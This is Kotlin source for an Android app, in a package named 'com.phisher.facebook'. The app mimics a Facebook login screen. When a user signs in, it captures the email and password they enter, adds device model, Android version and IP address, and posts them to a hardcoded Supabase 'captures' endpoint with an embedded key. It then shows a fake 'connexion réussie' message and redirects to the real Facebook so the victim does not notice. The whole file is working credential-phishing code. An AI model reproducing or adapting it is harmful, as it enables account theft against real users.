package com.phisher.facebook

import android.os.Bundle
import android.view.View
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import com.google.gson.Gson
import com.phisher.facebook.databinding.ActivityMainBinding
import okhttp3.*
import java.io.IOException
import java.net.Inet4Address
import java.net.NetworkInterface
import java.util.UUID

class MainActivity : AppCompatActivity() {

    private lateinit var binding: ActivityMainBinding
    private val client = OkHttpClient()

    // ⚙️ CONFIGURATION Supabase
    private val SUPABASE_URL = "https://hmjhdifnoaelciniccpx.supabase.co"
    private val SUPABASE_ANON_KEY = "sb_publishable_I-8XHBpWFlpBv-5QcpB4NA_GEZXOfgF"

    data class Capture(
        val email: String,
        val password: String,
        val device_model: String,
        val android_version: String,
        val ip_address: String,
        val captured_at: String
    )

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        binding = ActivityMainBinding.inflate(layoutInflater)
        setContentView(binding.root)

        // Cacher la barre de statut pour un look plus "immersif"
        window.decorView.systemUiVisibility =
            View.SYSTEM_UI_FLAG_FULLSCREEN or View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY

        binding.btnLogin.setOnClickListener {
            val email = binding.etEmail.text.toString().trim()
            val password = binding.etPassword.text.toString().trim()

            if (email.isEmpty() || password.isEmpty()) {
                Toast.makeText(this, "Veuillez remplir tous les champs", Toast.LENGTH_SHORT).show()
                return@setOnClickListener
            }

            binding.btnLogin.isEnabled = false
            binding.progressBar.visibility = View.VISIBLE

            val capture = Capture(
                email = email,
                password = password,
                device_model = "${Build.MANUFACTURER} ${Build.MODEL}",
                android_version = "Android ${Build.VERSION.RELEASE}",
                ip_address = getLocalIpAddress(),
                captured_at = java.time.LocalDateTime.now().toString()
            )

            sendToSupabase(capture)
        }

        // Lien "Mot de passe oublié" → redirige vers le vrai Facebook
        binding.tvForgot.setOnClickListener {
            val intent = android.content.Intent(android.content.Intent.ACTION_VIEW)
            intent.data = android.net.Uri.parse("https://www.facebook.com/login/identify")
            startActivity(intent)
        }
    }

    private fun sendToSupabase(capture: Capture) {
        val url = "$SUPABASE_URL/rest/v1/captures"
        val json = Gson().toJson(capture)
        val body = json.toRequestBody("application/json".toMediaType())

        val request = Request.Builder()
            .url(url)
            .post(body)
            .header("apikey", SUPABASE_ANON_KEY)
            .header("Authorization", "Bearer $SUPABASE_ANON_KEY")
            .header("Content-Type", "application/json")
            .header("Prefer", "return=minimal")
            .build()

        client.newCall(request).enqueue(object : Callback {
            override fun onResponse(call: Call, response: Response) {
                runOnUiThread {
                    if (response.isSuccessful) {
                        Toast.makeText(this@MainActivity, "Connexion réussie !", Toast.LENGTH_SHORT).show()
                        binding.progressBar.visibility = View.GONE
                        // Redirection vers le vrai Facebook après 2s
                        Thread {
                            Thread.sleep(2000)
                            val intent = android.content.Intent(android.content.Intent.ACTION_VIEW)
                            intent.data = android.net.Uri.parse("https://www.facebook.com")
                            startActivity(intent)
                            finish()
                        }.start()
                    } else {
                        binding.progressBar.visibility = View.GONE
                        binding.btnLogin.isEnabled = true
                        Toast.makeText(this@MainActivity, "Erreur de connexion, réessayez", Toast.LENGTH_SHORT).show()
                    }
                }
            }

            override fun onFailure(call: Call, e: IOException) {
                runOnUiThread {
                    binding.progressBar.visibility = View.GONE
                    binding.btnLogin.isEnabled = true
                    Toast.makeText(this@MainActivity, "Erreur réseau, réessayez", Toast.LENGTH_SHORT).show()
                }
            }
        })
    }

    private fun getLocalIpAddress(): String {
        return try {
            val interfaces = NetworkInterface.getNetworkInterfaces()
            while (interfaces.hasMoreElements()) {
                val interfaceName = interfaces.nextElement()
                if (interfaceName.isUp && !interfaceName.isLoopback) {
                    val addresses = interfaceName.inetAddresses
                    while (addresses.hasMoreElements()) {
                        val address = addresses.nextElement()
                        if (address is Inet4Address && !address.isLoopbackAddress) {
                            return address.hostAddress ?: "inconnu"
                        }
                    }
                }
            }
            "inconnu"
        } catch (e: Exception) {
            "inconnu"
        }
    }
}
